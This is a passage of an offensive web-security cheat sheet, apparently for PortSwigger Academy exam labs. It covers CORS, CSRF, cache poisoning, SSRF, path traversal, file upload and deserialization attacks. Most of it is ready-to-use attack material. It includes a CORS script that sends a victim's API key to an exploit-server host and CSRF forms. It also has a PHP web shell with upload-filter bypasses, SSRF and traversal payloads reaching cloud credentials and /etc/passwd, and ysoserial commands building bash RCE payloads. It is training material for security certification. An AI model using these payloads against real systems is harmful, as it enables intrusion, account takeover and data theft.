> Hand-cursor on hover = decoy sits exactly over the clickable element. Decoy text must stay
> inside the iframe's width/height box or clicks miss. **Lab:** *Multistep clickjacking.*

## CORS Misconfiguration

Goal: make the VICTIM's browser fetch the target's secret endpoint WITH their cookies, read the response (SOP normally blocks this), send it to you. You host JS on the exploit server → Deliver to victim → read the exfil. Stage 1-2 (steal admin API key / data).

**Step 1 — find the secret endpoint.** Log in (`wiener:peter`), find the request returning sensitive data — usually `GET /accountDetails` (contains `apikey`). That's what you read as admin.

**Step 2 — test CORS.** Add `Origin: https://evil.com`, read the response headers:

| Response | Variant | Exploitable |
|---|---|---|
| `Access-Control-Allow-Origin: https://evil.com` + `Allow-Credentials: true` | reflection | YES (most common) |
| `Access-Control-Allow-Origin: null` | null origin | YES (sandbox iframe) |
| trusts any subdomain / `https://target.com.evil` / `https://evil.target.com` | weak regex | YES |
| `Access-Control-Allow-Origin: *` | wildcard | NO (blocked with credentials) |
| no ACAO reflected | — | NO |

**Step 3 — payload (host in exploit-server Body):**

*Reflection (main case):*
```html
<script>
fetch('https://TARGET.web-security-academy.net/accountDetails',{credentials:'include'})
  .then(r=>r.text())
  .then(d=>fetch('https://YOUR-EXPLOIT.exploit-server.net/log?key='+encodeURIComponent(d)));
</script>
```

*null origin* — deliver from a sandboxed iframe so Origin becomes `null`:
```html
<iframe sandbox="allow-scripts allow-top-navigation allow-forms" srcdoc="
<script>
fetch('https://TARGET/accountDetails',{credentials:'include'})
 .then(r=>r.text()).then(d=>location='https://YOUR-EXPLOIT.exploit-server.net/log?key='+encodeURIComponent(d));
</script>"></iframe>
```

*trusted insecure subdomain* — ACAO reflects any subdomain incl. `http://`. No MITM → find an XSS on an `http://` subdomain (e.g. the stock checker `http://stock.TARGET/?productId=`) and run the SAME fetch from there. Lab: *CORS with trusted insecure protocols.*

**Step 4 — collect.** Store → **Deliver to victim** → open exploit-server **Access log** → line `GET /log?key=...` → that's the admin API key → submit.

> Stuck? (1) must **Deliver to victim** — your own data leaks anyway, the admin key only arrives when the victim runs the JS. (2) `credentials:'include'` is mandatory (without it you read as anon). (3) result is in the **Access log**, not the response. (4) `*` is NOT exploitable with credentials.

---

## CSRF — Cross-Site Request Forgery

**When to look for it:** state-changing requests (change email/password, transfer, role) that rely on cookies for auth. Stage 2. Check the anti-CSRF token's actual validation.

### Token-defense failures
```
# token not validated on this method      → POST → GET (drop the token)
# validation depends on token PRESENCE     → delete the token param entirely
# token not tied to the session            → use YOUR own valid token in victim's request
# token tied to a non-session cookie        → set it via a separate injection/header
# token duplicated in a cookie (double-submit) → inject a known cookie value
```

### SameSite bypasses
```
# Lax (default): top-level GET navigations send the cookie → use a GET-based state change,
#   or _method=POST override, or a client-side redirect from an on-site open redirect.
# Strict: use an on-site gadget (client-side redirect, sibling-domain cookie) to issue the request same-site.
```

### PoC (exploit server)
```html
<form action="https://TARGET/my-account/change-email" method="POST">
  <input name="email" value="attacker@evil.com">
</form>
<script>document.forms[0].submit()</script>
```
> Burp: Engagement tools → Generate CSRF PoC → host on exploit server → Deliver to victim.

**Variant — token validation depends on request method (`POST`→`GET`).** When the endpoint checks the CSRF token on `POST` but **skips it on `GET`**, convert to a GET form and drop the token. A form with no `method` defaults to GET — set it explicitly so it's unambiguous:
```html
<form action="https://TARGET/my-account/change-email" method="GET">
  <input type="hidden" name="email" value="attacker@evil.com">
</form>
<script>document.forms[0].submit();</script>
```
> **Verify in Repeater first** (this is the deciding test): on the original `POST` request, right-click → **Change request method** → it becomes `GET ...?email=...&csrf=...` → **delete the `csrf` param** → send.
> - Email changes / 302 ⇒ token skipped on GET ⇒ ship the GET PoC above.
> - "Invalid CSRF token" / 400 ⇒ not this variant ⇒ check the other token-defense failures.
> Gotchas: **Deliver to victim** (not "View exploit" — that hits your own account); omit the `csrf` input entirely; email must differ from the victim's current one.

## Prototype Pollution

**When to look for it:** JSON input merged into objects, query/body params with bracket notation, client-side libs. Stage 2 (server-side priv-esc) or XSS gadget (client-side).

### Server-side (Node.js)
```json
{"__proto__":{"isAdmin":true}}
{"__proto__":{"role":"admin"}}
{"constructor":{"prototype":{"isAdmin":true}}}
```
> Submit alongside the normal body. If a later check reads `user.isAdmin` from a fresh object, it inherits the polluted prototype → privilege escalation. Can chain to RCE via gadget (e.g. polluted `shell`/`NODE_OPTIONS`/EJS `outputFunctionName`).

### Client-side
```
?__proto__[foo]=bar            ?constructor[prototype][foo]=bar
# DOM Invader → enable "Prototype pollution" → it finds the source and a gadget → DOM XSS
```

# Host Header Attacks

**When to look for it:** password reset, absolute URLs in responses/emails, redirects, admin access decisions, cache keys. Stage 1-3. Host header is attacker-controlled input the app often trusts.

### Methodology
```
# arbitrary Host → still 200? where does it land (reset email / redirect / absolute URL / cache)?
# if Host validated, try the override headers:
X-Forwarded-Host: HOST      X-Host: HOST      X-Forwarded-Server: HOST
# other bypasses: duplicate Host header, absolute URL in request line + Host: HOST, Host: real:HOST
```

### Vectors
```
# Password reset poisoning (Stage 1) — reset link domain from Host/XFH
POST /forgot-password  (username=victim)   Host: HOST   (or X-Forwarded-Host: HOST)
#   victim clicks emailed link → token hits HOST

# Authentication bypass (admin only from localhost)
GET /admin    Host: localhost

# Web cache poisoning via Host — Host reflected into absolute URL / <script src> (see below)

# Routing-based SSRF (Stage 3) — front-end proxies by Host → reach internal (localhost:6566)
Host: 192.168.0.1
```
> First reflex on any "validated" app: try `X-Forwarded-Host` in parallel with `Host`. Half of them trust XFH blindly.

# Web Cache Poisoning

**When to look for it:** cached pages (`X-Cache`, `Age`, `Cache-Control` headers, CDN), responses that reflect request headers into HTML/redirects. Stage 1 (serve a payload to other users).

### Methodology
```
# 1. add a cache buster while testing so you don't poison yourself: ?cb=123
# 2. find an UNKEYED input (reflected but not part of the cache key)
#    Param Miner → "Guess headers" / "Guess parameters"
#    classic unkeyed headers: X-Forwarded-Host, X-Forwarded-Scheme, X-Host, X-Original-URL
# 3. confirm it reflects somewhere dangerous (<script src>, redirect Location, <link>)
# 4. send the poisoned request without the cache buster → re-request → X-Cache: hit with your payload
```

### Payloads
```
# unkeyed header reflected into a script import → victim loads attacker JS
X-Forwarded-Host: HOST       →  <script src="//HOST/resource.js">   (host //HOST/resource.js)
# scheme downgrade / redirect poisoning
X-Forwarded-Scheme: nothing  /  X-Forwarded-Proto: http
# cache key flaws: unkeyed query params, parameter cloaking, fat GET (body on GET), ambiguous requests
```

### Fat GET request — body parameter overrides, cache keys on the query only

**When:** a JSONP endpoint (`/js/geolocate.js?callback=...`) imported by every page, where the app reads `callback` from the **request body** but the cache key is derived only from the **query string** in the request line. Classic "fat GET" (a GET carrying a body).

The desync that makes it work: the app prefers the **body** `callback`, so you control the response; the cache stores it under the **unchanged URL** every page imports → your payload is served to all visitors.

```http
GET /js/geolocate.js?callback=setCountryCookie HTTP/2
Host: TARGET.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 32

callback=alert(document.cookie);
```

Response (the body `callback` won, the query `callback` is still the cache key):
```
X-Cache-Key: /js/geolocate.js?callback=setCountryCookie
...
alert(document.cookie);({"country" : "United Kingdom"})
```

**Workflow:**
```
1. Confirm override: body callback=alert(document.cookie); → response calls alert(...), X-Cache-Key unchanged
2. Test safely with a cache buster in the QUERY (own key): ?callback=setCountryCookie&cb=1
     send twice → X-Cache: miss then hit, body still your alert → override is cacheable
3. Poison the real key: REMOVE the buster (query must be exactly ?callback=setCountryCookie)
     send → X-Cache: miss → send again → X-Cache: hit
4. Victim visits any page → imports that URL → cached alert(document.cookie) fires → solved
```

> Keep `Content-Type: application/x-www-form-urlencoded` or the app won't parse the body `callback`. On HTTP/2 Burp recomputes `Content-Length` from the real body — count it (`callback=alert(document.cookie);` = 32) or let Burp fix it. **Final poison must carry NO cache buster** — the victim requests the plain URL, so that exact key must be poisoned. Re-send until `X-Cache: hit`, then wait for the bot.

**Related cache-key flaws (same family — unkeyed input the app still honours):**
- **Parameter cloaking** — cache strips `utm_content` from the key but the app parses `callback=x&utm_content=1;callback=evil` (`;` cloaks a second `callback` the cache ignores).
- **Unkeyed query param** — a specific param excluded from the key but reflected (e.g. cached `?param=` with Param Miner → "Guess params").

**Lab:** Web cache poisoning via a fat GET request.

### Web Cache Poisoning — Quick Decision Tree
```
Response cached (X-Cache/Age) and reflects a header?
  ├── Param Miner → unkeyed header/param
  ├── reflects into <script src> / redirect?  → poison → victim gets attacker JS
  └── confirm: re-request, see X-Cache: hit carrying your payload
```

# Server-Side Attacks

## SSRF — Server-Side Request Forgery

**When to look for it:** any parameter holding a URL/host/path the server fetches — webhooks, URL preview, PDF/image from URL, import-from-URL, `stockApi`, SAML, avatar-by-URL, proxy params. Stage 3. **Exam internal target: `localhost:6566`** (admin interface / file-read service).

### Basic
```
http://localhost/admin
http://127.0.0.1:6566/
http://localhost:6566/admin/delete?username=carlos
```

### Blacklist / filter bypass
```
# alternate loopback representations
http://127.1/            http://0/            http://[::1]/        http://127.0.0.1.
http://2130706433/       (decimal)            http://0x7f000001/   (hex)
http://127.0.0.1:80\@evil.com/                http://evil.com#@127.0.0.1/
# case / double-URL-encode the blocked word
http://localhost  → http://LOCALHOST  →  %6c%6f%63%61%6c%68%6f%73%74
```

### Filter bypass via open redirection
When only a whitelisted domain is allowed but it has an open redirect:
```
stockApi=http://TARGET/product/nextProduct?path=http://192.168.0.68:8080/admin
```
> The server follows the redirect to the internal host. Chain SSRF through the app's own redirect.

### Whitelist bypass
```
# embed the allowed host in userinfo/fragment
https://expected-host@192.168.0.1/
https://192.168.0.1#expected-host/
# DNS that resolves to internal (rebinding)
```

### Blind SSRF
```
# detect via Collaborator
stockApi=http://COLLAB
# then pivot: scan internal ports, hit metadata (cloud), reach localhost:6566
```

### Cloud metadata (if the lab is cloud-shaped)
```
http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

### SSRF — Quick Decision Tree
```
Param holds a URL the server fetches?
  ├── direct    → http://localhost:6566/...  (reach the internal admin/file service)
  ├── blacklist → 127.1 / [::1] / decimal IP / double-encode the host
  ├── whitelist → open-redirect chain, or user@ / #fragment tricks
  └── blind     → http://COLLAB to confirm, then brute internal ports / hit 6566
```

## Path Traversal / Directory Traversal

**When to look for it:** any parameter naming a file — `?filename=`, `?file=`, `?path=`, `?page=`, `?doc=`, image loaders (`/loadImage?filename=`), download/export, avatar-by-name. Stage 3 (read /home/carlos/secret or /etc/passwd).

### Core payloads
```
../../../../etc/passwd
../../../../home/carlos/secret
..\..\..\..\windows\win.ini          (Windows)
```

### Bypass ladder (try in order)
```
# 1. absolute path (no traversal needed)
/etc/passwd
# 2. URL-encode the separators
..%2f..%2f..%2f..%2fetc%2fpasswd
%2e%2e%2f%2e%2e%2f...
# 3. double URL-encode (proxy decodes once, app decodes again)
..%252f..%252f..%252fetc%252fpasswd
# 4. non-recursive strip (filter removes ../ once, not repeatedly)
....//....//....//etc/passwd
..././..././etc/passwd
# 5. validation of start of path (expects /var/www/images/)
/var/www/images/../../../etc/passwd
# 6. required extension (expects .png) — null byte (legacy)
../../../etc/passwd%00.png
# 7. UTF-8 / overlong encoding
..%c0%af..%c0%af etc
```

### Path Traversal — Quick Decision Tree
```
filename/path param?
  ├── ../../../etc/passwd works?           → done
  ├── sequences stripped                   → ....// (non-recursive) or double-encode %252f
  ├── must start with /var/www/images/     → prefix it, then ../../../
  ├── must end with .png                   → %00.png (legacy) or path/to/secret%00.png
  └── proxy decodes                        → double URL-encode
```

## File Upload Abuse

**When to look for it:** avatar/profile image upload, document/attachment upload, import features. Stage 2-3. Goal: RCE web shell (read secret), or stored XSS via SVG/HTML when the server will not execute code.

### Core model — three questions
1. Where is the file stored/served from? (e.g. `/files/avatars/NAME`)
2. Does that host EXECUTE code? If the app blacklists `.php`, it would execute PHP. A static image host returns source/downloads instead — then pivot to SVG XSS.
3. What gates the upload? Content-Type, extension, magic bytes, size.

> Verify execution: upload, then `GET /files/avatars/shell.php?cmd=id`. `uid=...` = RCE. Source shown = static host → SVG XSS.

### Web shell
```php
<?php system($_GET['cmd']); ?>
```
Then: `/files/avatars/shell.php?cmd=cat /home/carlos/secret`

### Bypasses
```
# Content-Type restriction: set the multipart part header
Content-Type: image/jpeg          (keep filename="shell.php")

# Extension blacklist: alternate executable extensions
shell.phtml  shell.php5  shell.php7  shell.pht  shell.phar
# case (if check is case-sensitive)
shell.pHp  shell.PHP

# .htaccess override (canonical blacklist-bypass):
#   1. upload a file named .htaccess  (Content-Type: text/plain) with body:
AddType application/x-httpd-php .l33t
#   2. upload shell.l33t  → Apache runs it as PHP

# Obfuscated extension
shell.php.jpg           (if only last extension checked)
shell.php%00.jpg        (real null byte — Burp select %00, Ctrl+Shift+U; legacy)
shell.php.              (trailing dot)   shell.php%20   (trailing space)

# Path traversal in filename (escape to an executable dir)
filename="../shell.php"      filename="..%2fshell.php"

# Magic-byte / polyglot (content is validated)
GIF8;
<?php system($_GET['cmd']); ?>
```

### Stored XSS via upload (host will not execute code)
```xml
<?xml version="1.0"?>
<svg xmlns="http://www.w3.org/2000/svg"><script>alert(document.domain)</script></svg>
```
Open the file at its URL directly. Served as `image/svg+xml` / `text/html` → script runs in the app origin → steal session.

### File Upload — Quick Decision Tree
```
Upload accepts a file?
  ├── .php uploads + executes?            → web shell → ?cmd=cat /home/carlos/secret
  ├── Content-Type checked                → set image/jpeg, keep .php
  ├── .php blacklisted                    → .phtml / .php5 ; else .htaccess → .l33t
  ├── content validated                   → prepend GIF8; magic bytes
  ├── stored on static host (no exec)     → SVG/HTML XSS → steal session
  └── "Missing parameter" when filed      → that field is text; find the real upload endpoint
```

## Insecure Deserialization

> **Core idea:** serialization saves *state*, not code. The class definition already lives on the server.
> So a user-supplied serialized blob is an instruction: *"instantiate class X with these field values."*
> The developer thinks they are reading data. They are running a constructor.

### Mental Model — three independent levels of control

Same two-task discipline as SQLi, but here there are three layers. Establish which one you have before choosing an attack.

| Level               | Question                                                     | What I control                         |
| ------------------- | ------------------------------------------------------------ | -------------------------------------- |
| **1. Data**         | Can I change field *values*?                                 | `isAdmin=false` → `true`               |
| **2. Type / class** | Can I change the *type* of a field, or swap the whole class? | `"1"` → `1`; `User` → `CustomTemplate` |
| **3. Execution**    | Which method fires *automatically* on deserialization?       | magic method → gadget chain → RCE      |

**Gadget** — a code fragment already present in the app or its dependencies that does something useful to an attacker. Not a vulnerability on its own.
**Gadget chain** — gadgets linked so the output of one feeds the next, ending in a dangerous sink.
**Kick-off gadget** — the first one, triggered by deserialization itself. **Sink gadget** — the last one, the one with impact.

> This is ROP for web apps. You never inject code — you reorder code that is already there.

### Magic Methods — the engine

A magic method is one the language calls *by itself*. Deserialization inevitably triggers some of them. That is the entry point into execution.

| Language | Method | Fires when |
|---|---|---|
| PHP | `__wakeup()` | immediately after `unserialize()` |
| PHP | `__destruct()` | object destroyed (end of script) — **most common vector** |
| PHP | `__toString()` | object used as a string (echo, concat, comparison) |
| PHP | `__call()` / `__get()` | undefined method called / undefined property read |
| PHP | `__unserialize()` | PHP 7.4+, takes priority over `__wakeup()` |
| Java | `readObject()` | during `ObjectInputStream.readObject()` |
| Java | `readResolve()`, `finalize()` | object substitution / GC |
| Python | `__reduce__()` | pickle calls it to rebuild — returns `(callable, args)` → **direct RCE** |
| Ruby | `_load`, `method_missing`, `hash` | `Marshal.load` / undefined method call |

### Detection — Format Signatures

**First and most important skill.** Most missed deserialization bugs are missed because nobody decoded the blob.
Habit: every long unreadable value → `base64 -d | xxd | head`.

| Stack                | Signature                                | Note                                                      |
| -------------------- | ---------------------------------------- | --------------------------------------------------------- |
| PHP                  | `O:4:"User":2:{...}`                     | plaintext, readable                                       |
| Java                 | `rO0AB` (b64) / `\xac\xed\x00\x05` (raw) | also `Content-Type: application/x-java-serialized-object` |
| .NET BinaryFormatter | `AAEAAAD/////`                           | often inside ViewState                                    |
| ASP.NET ViewState    | `__VIEWSTATE=/wEP...`                    | key question: is MAC enabled                              |
| Python pickle        | `gASV` / `(dp0` / `\x80\x04`             | protocol 4 = `\x80\x04`                                   |
| Ruby Marshal         | `BAh` / `\x04\x08`                       | `BAhb` array, `BAh7` hash                                 |
| Node node-serialize  | `{"rce":"_$$ND_FUNC$$_...`               | function smuggled in JSON                                 |
| Jackson (Java)       | `"@class":"..."`                         | polymorphic typing                                        |
| YAML                 | `!!python/object:`, `!ruby/object:`      | type tags                                                 |
| —                    | `H4sIA`                                  | **gzip** — decompress, then re-check                      |

### PHP Serialization Format

```
O:4:"User":2:{s:8:"username";s:6:"wiener";s:5:"admin";b:1;}
│ │   │    |  | │    │
│ │   │     │  │ │    └── value
│ │   │     │  │ └── byte length of the string
│ │   │     │  └── type: s = string
│ │   │     └── attribute count
│ │   └── class name
│ └── byte length of class name
└── O = Object
```

| Token | Meaning |
|---|---|
| `O:4:"User":2` | object, class name 4 bytes, 2 attributes |
| `s:8:"username"` | string, 8 bytes |
| `b:0` / `b:1` | boolean false / true |
| `i:42` | integer |
| `d:3.14` | double |
| `a:2:{...}` | array of 2 |
| `N;` | null |

> **Failure mode #1 — length fields.** Changing a value means recounting its length **in bytes, not characters**.
> `s:6:"wiener"` → `administrator` must become `s:13:"administrator"`. Cyrillic is 2 bytes/char in UTF-8.
> Adding or removing an attribute means updating the attribute counter too.

> **Failure mode #2 — null bytes in private/protected properties.**
> private → `\0ClassName\0property` · protected → `\0*\0property`
> The null bytes **count toward the length**. They are silently lost on clipboard copy — generate the payload with a script, never by hand.

> **Failure mode #3 — URL encoding.** PortSwigger cookies are URL-encoded *on top of* base64. The trailing `=` appears as `%3d`.
> In Repeater turn **off** "URL-encode as you type", or you get `%253d` and a 500 that looks like a broken payload.

### Where to Look

- **Cookies** — session, "remember me", cart, UI prefs
- **Hidden form fields** — `__VIEWSTATE`, multi-step wizard state
- **URL / POST params** — anything that looks like base64 noise
- **HTTP headers** — custom `X-` headers
- **API bodies** — REST, SOAP, RMI, JMX, message queues
- **File uploads** — the PHAR vector; also YAML "config" uploads
- **Cache / backend** — Redis, Memcached. SSRF to Redis + app deserializing cache values = full chain
- **Database fields** — written serialized, read with `unserialize()`

Black-box tell: a value that (a) looks like base64 or a structured binary, (b) is stable across requests but *changes after you change an account setting*. Flip one byte in the middle — a stack trace mentioning `readObject` / `unserialize()` is the jackpot.

### PHP Deserialization — PrivEsc Checklist (no RCE, no gadgets)

The fast path: become admin / another user by editing the serialized object itself. No source, no gadget chain, no exploit server. This is **Levels 1–2** as a runnable sequence — try it **before** any RCE hunt, it solves most BSCP deserialization labs.

```
□ 1. FIND the blob      — session / "stay-logged-in" cookie, hidden field, param that looks like noise
□ 2. DECODE it          — base64 -d (often URL-decode first: %3d→= ). Expect PHP: O:4:"User":2:{...}
□ 3. SIGNED?            — trailing .<hex/base64> or a separate mac/sig param?
                           YES → stop; find the secret first (.env, phpinfo, framework default). Editing is futile.
                           NO  → plaintext O:... → edit freely. Go on.
□ 4. SPOT the authz field — in the decoded object, look for:
                           admin / is_admin / isAdmin / role / access_level / privilege / user_id / account_type
□ 5a. FLIP the VALUE (Level 1):
                           b:0 → b:1            (admin;b:0  →  admin;b:1)
                           "user" → "admin"     (remember: recount the byte length!)
                           user_id → target's id
□ 5b. If a check uses == (loose compare), FLIP the TYPE instead (Level 2):
                           password string → i:0     (PHP7: 0 == "non-numeric" → true → no-password login)
                           swap s:.. for i:0 / b:1 / N;
□ 6. FIX the lengths     — s:N counts BYTES not chars. "admin"(5) → "administrator"(13) ⇒ s:13.
                           Added/removed a property? update the object's attribute count: O:4:"User":2 → :3
                           Private/protected key? needs null bytes \0Class\0prop and they COUNT in the length.
□ 7. RE-ENCODE          — base64_encode, then URL-encode so trailing = becomes %3d.
                           In Burp: turn OFF "URL-encode as you type" (else =→%253d → 500).
□ 8. SEND & verify      — look for the privilege: /admin now 200, role shown as admin, another user's data.
```

**Field cheat-sheet — what to grep for in the decoded object:**

| Field seen                    | Change to                       | Effect                                   |
| ----------------------------- | ------------------------------- | ---------------------------------------- |
| `s:5:"admin";b:0`             | `b:1`                           | admin flag on                            |
| `s:4:"role";s:4:"user"`       | `s:5:"admin"` (fix `s:4`→`s:5`) | role swap                                |
| `s:7:"user_id";i:19`          | another user's id               | horizontal takeover                      |
| `s:8:"password";s:32:"<md5>"` | `i:0`                           | `==` bypass → login without the password |
| `s:9:"isLoggedIn";b:0`        | `b:1`                           | session forge                            |

> **Why this is the right first move:** PrivEsc via attribute/type edit needs *nothing* but the decoded cookie — no library knowledge, no classpath, no exploit server. The gadget-chain RCE path (Levels 3–6) is only for when there is **no logic-controlling field** in the object. Read [Level 1](#level-1--modifying-object-attributes) and [Level 2](#level-2--modifying-data-types) for the mechanics; see the three **Failure modes** in [PHP Serialization Format](#php-serialization-format) — byte-length, null bytes, URL-encoding — which is where 90% of "it won't deserialize" time goes.

### Level 1 — Modifying Object Attributes

The object carries an authorization-relevant field in cleartext.

```
O:4:"User":2:{s:8:"username";s:6:"wiener";s:5:"admin";b:0;}
                                                       ^^^
O:4:"User":2:{s:8:"username";s:6:"wiener";s:5:"admin";b:1;}
```

**Root cause, stated properly:** the app treats the client-held object as the source of truth about privileges, instead of deriving them server-side from the session ID. Encrypting the cookie only hides the symptom — the trust boundary is still in the wrong place.

Burp workflow: Repeater → select value → `Ctrl+Shift+B` decode → edit → `Ctrl+B` encode. Watch the `=` / `%3d`.

### Level 2 — Modifying Data Types

The format carries the *type*, so `string` can become `integer` or `boolean`. Lethal with PHP loose comparison (`==`).

| Expression | PHP 5/7 | PHP 8 | Use |
|---|---|---|---|
| `0 == "Example"` | true | false | bypass string comparison |
| `"abc" == 0` | true | false | classic |
| `"1" == "01"` | true | true | numeric strings |
| `null == false` | true | true | — |
| `"0e123" == "0e456"` | true | true | **magic hash** — bypasses MD5 comparison |

```php
// server: if ($user->password == $providedPassword) { login(); }

// original
O:4:"User":2:{s:8:"username";s:13:"administrator";s:8:"password";s:32:"5f4dcc3b...";}

// swap the TYPE of password: string -> integer 0
O:4:"User":2:{s:8:"username";s:13:"administrator";s:8:"password";i:0;}
// PHP 7: 0 == "any_non_numeric_string" -> true -> login with no password
```

**Magic hashes** (when the app uses `==` on hashes):
```
md5("240610708") = 0e462097431906509019562988736854
md5("QNKCDZO")   = 0e830400451993494058024219903391
sha1("aaroZmOk") = 0e66507019969427134894567494305185566735
```

### Level 3 — Abusing Application Functionality

No library gadget chain needed — a class in the app itself does something dangerous in its destructor.

```php
class CustomTemplate {
    private $template_file_path;
    public function __destruct() {
        unlink($this->template_file_path);   // arbitrary file delete
    }
}
```

Method: find source → grep for magic methods → assess what each does → hand-build that object and submit it instead of the expected one.

#### Getting the Source — editor backup files

**Append `~` to any script path.** Vim, emacs and gedit leave a backup copy next to the original. The web server has no handler for `.php~`, so instead of executing it, it serves it as **plaintext**.

```
GET /libs/CustomTemplate.php     → executed, returns nothing useful
GET /libs/CustomTemplate.php~    → raw PHP source
```

Full list worth fuzzing once a script path is known:

| Suffix / pattern | Origin |
|---|---|
| `file.php~` | vim / emacs / gedit backup |
| `.file.php.swp`, `.swo` | vim swap file (still open, or crashed session) |
| `file.php.bak`, `.old`, `.orig`, `.save` | manual backup |
| `file.php.txt`, `.php.dist`, `.php.example` | shipped samples / disabled configs |
| `file.php.1`, `.2` | rotation |
| `#file.php#` | emacs autosave |
| `file.phps` | PHP source-highlight handler |
| `file.php.disabled`, `.php_bak` | ad-hoc |

```bash
ffuf -u 'https://TARGET/libs/CustomTemplate.phpFUZZ' -w suffixes.txt -mc 200
# suffixes.txt: ~ .bak .old .orig .save .txt .dist .swp .swo ~1 %7e
```

> `~` is sometimes stripped by proxies or normalized by the client — send `%7e` as a fallback.
> Same trick applies to any server-side extension: `.asp~`, `.jsp~`, `.py~`, and to configs: `web.config~`, `.env~`, `wp-config.php~`.

> **Why this matters beyond one lab:** PHP deserialization is close to blind without source. This single character turns a Level 5 blind gadget-hunt into a Level 3/4 read-the-code exercise. Add it to the recon checklist, not just the deserialization one.

### Level 4 — Arbitrary Object Injection (PHP)

`unserialize()` builds the class **named in the string**, not the class the code expects. The type error happens *later* — the destructor has already run.

```
// expected
O:4:"User":1:{s:8:"username";s:6:"wiener";}

// substitute an entirely different class
// NOTE: lock_file_path is a PRIVATE property → key needs null-byte mangling
// \0CustomTemplate\0lock_file_path = 30 bytes (see Failure mode #2). Plain s:14:"lock_file_path" silently fails.
O:14:"CustomTemplate":1:{s:30:"\0CustomTemplate\0lock_file_path";s:23:"/home/carlos/morale.txt";}
```

> **The `unserialize() failed` debug loop (from practice).** Symptom: `Uncaught Exception: unserialize() failed`. Causes, in order of likelihood:
> 1. **Missing null bytes** on a private/protected property key → wrong byte length → malformed. Generate with a script.
> 2. **Encoding.** The app `urldecode()`s the cookie (original ends in `%3d`/`%3d%3d`), so a bare trailing `=` gets mangled by the cookie parser — URL-encode your base64 so `=` → `%3d`. (Burp auto-encoding the other way gives `%253d` — equally broken.)
> 3. **Length mismatch** anywhere — recount in **bytes**.
> Confirm the envelope first: `base64 -d` the **original** cookie. Plain `O:...` with no trailing `.hex` = no signature, swap freely. A `.`-separated blob = signed → need the key, swap won't work.

### Level 5 — Pre-built Gadget Chains

When app classes are not enough, move the attack from the app to its **dependencies**.

**Java — ysoserial**

*Setup:* wrapper at `~/.local/bin/ysoserial` so it runs like any other tool.
A symlink does **not** work — a `.jar` is not executable, it needs `java -jar`.

```bash
#!/usr/bin/env bash
JAR="${YSOSERIAL_JAR:-/home/kali/htb/swigger/ysoserial.jar}"
[ -f "$JAR" ] || { echo "ysoserial: jar not found at $JAR (set YSOSERIAL_JAR)" >&2; exit 1; }
exec java \
  --add-opens=java.base/java.util=ALL-UNNAMED \
  --add-opens=java.base/java.util.concurrent=ALL-UNNAMED \
  --add-opens=java.base/java.lang=ALL-UNNAMED \
  --add-opens=java.base/java.lang.reflect=ALL-UNNAMED \
  --add-opens=java.base/java.io=ALL-UNNAMED \
  --add-opens=java.base/java.net=ALL-UNNAMED \
  --add-opens=java.base/java.security=ALL-UNNAMED \
  --add-opens=java.base/java.text=ALL-UNNAMED \
  --add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.trax=ALL-UNNAMED \
  --add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.runtime=ALL-UNNAMED \
  -jar "$JAR" "$@"
```

> **Why `--add-opens` is mandatory on JDK 9+.** ysoserial builds its chains with reflection into JDK internals.
> Since JEP 261 (module system) that is blocked by default:
> `InaccessibleObjectException: module java.base does not "opens java.util" to unnamed module`
> This is **not** a broken payload and not a wrong gadget — it is the *generator* failing locally, before anything is sent.
> Recognise the exception name and you save an hour.

**`--add-opens` adds no libraries.** It grants *reflective access* to packages that were always present.
`--add-opens java.base/java.util=ALL-UNNAMED` = "module `java.base`, package `java.util` → open it to classpath code".
The flags map 1:1 onto the classes a given chain reflects into, which is why different gadgets need different sets:

| Flag | Needed by |
|---|---|
| `java.base/java.util` | `HashMap` / `HashSet` / `PriorityQueue` internals — every Commons chain |
| `java.base/java.net` | `URL` — URLDNS and anything reusing it |
| `java.xml/...xsltc.trax` | **`TemplatesImpl`** — the bytecode-loading gadget (CC2, CC4, many others) |
| `java.xml/...xsltc.runtime` | its runtime dependency |

**Two error planes — never confuse them.** One is local, one is remote, and each has its own fix:

| | `InaccessibleObjectException` | `ClassNotFoundException` |
|---|---|---|
| Where | your own machine | the target server |
| When | during generation, before anything is sent | during deserialization |
| Means | your JDK blocks reflection | the **target** lacks the library |
| Fix | `--add-opens` | a different gadget |

> The server never sees `--add-opens`. Those flags live only for the duration of the local `java` run.
> What goes on the wire is a byte stream starting `ac ed 00 05`, indifferent to how it was produced.
> Mixing the two planes means changing gadgets when the local launch is at fault, or vice versa.

**Usage**

```bash
ysoserial -h                                        # list gadgets + their library deps

ysoserial CommonsCollections6 'CMD' | base64 -w0    # standard: RCE payload, base64
ysoserial CommonsCollections6 'CMD' | base64 -w0 | jq -sRr @uri   # + URL-encode (cookies)
ysoserial CommonsCollections6 'CMD' > payload.bin   # raw, for a request body
ysoserial URLDNS 'http://ID.oastify.com' | base64 -w0             # DETECTION, not RCE

YSOSERIAL_JAR=/path/other.jar ysoserial -h          # one-off different jar
```

**Spaces and pipes break direct exec** — the gadget calls `Runtime.exec(String)`, which does no shell parsing.
Wrap anything non-trivial:

```bash
ysoserial CommonsCollections6 'bash -c {echo,<BASE64_OF_COMMAND>}|{base64,-d}|{bash,-i}'
```

**Verify the output is real before sending:**
```bash
ysoserial URLDNS 'http://x' | xxd | head -1     # must start: ac ed 00 05
```

> Old gadgets (`Jdk7u21`, some Hibernate/Spring) will not build on JDK 21+ even with `--add-opens` —
> they reference classes removed from the JDK. Fallback: install `openjdk-11-jdk` and point the wrapper's
> `java` at `/usr/lib/jvm/java-11-openjdk-amd64/bin/java`.

**Selection order on an unknown Java target:**
1. `URLDNS` → Collaborator. Confirms deserialization happens at all. Never skip this.
2. **GadgetProbe** → enumerate what is actually on the classpath.
3. Only then pick an RCE gadget matching a library that is confirmed present.
4. If nothing is known and probing is impossible: `Jdk7u21` (needs no third-party library).

| Gadget | Library | Note |
|---|---|---|
| CommonsCollections **1,3,5,6,7** | `commons-collections:3.1` → package `org.apache.commons.collections` | the classic |
| CommonsCollections **2,4** | `commons-collections4:4.0` → package `org.apache.commons.collections4` | **different artifact, not a newer version** |
| CommonsBeanutils1 | commons-beanutils | Jenkins / Spring |
| Spring1 / Spring2 | spring-core | — |
| Groovy1 / Hibernate1 | groovy / hibernate | — |
| **Jdk7u21** | JDK only | **no third-party libs** — try when nothing is known |
| **URLDNS** | JDK only | not RCE — **detection**: forces a DNS lookup |

> `commons-collections` and `commons-collections4` are **two separate libraries that can both be installed**,
> not two versions of one. The Java package name differs by the digit `4`. This is the single most common
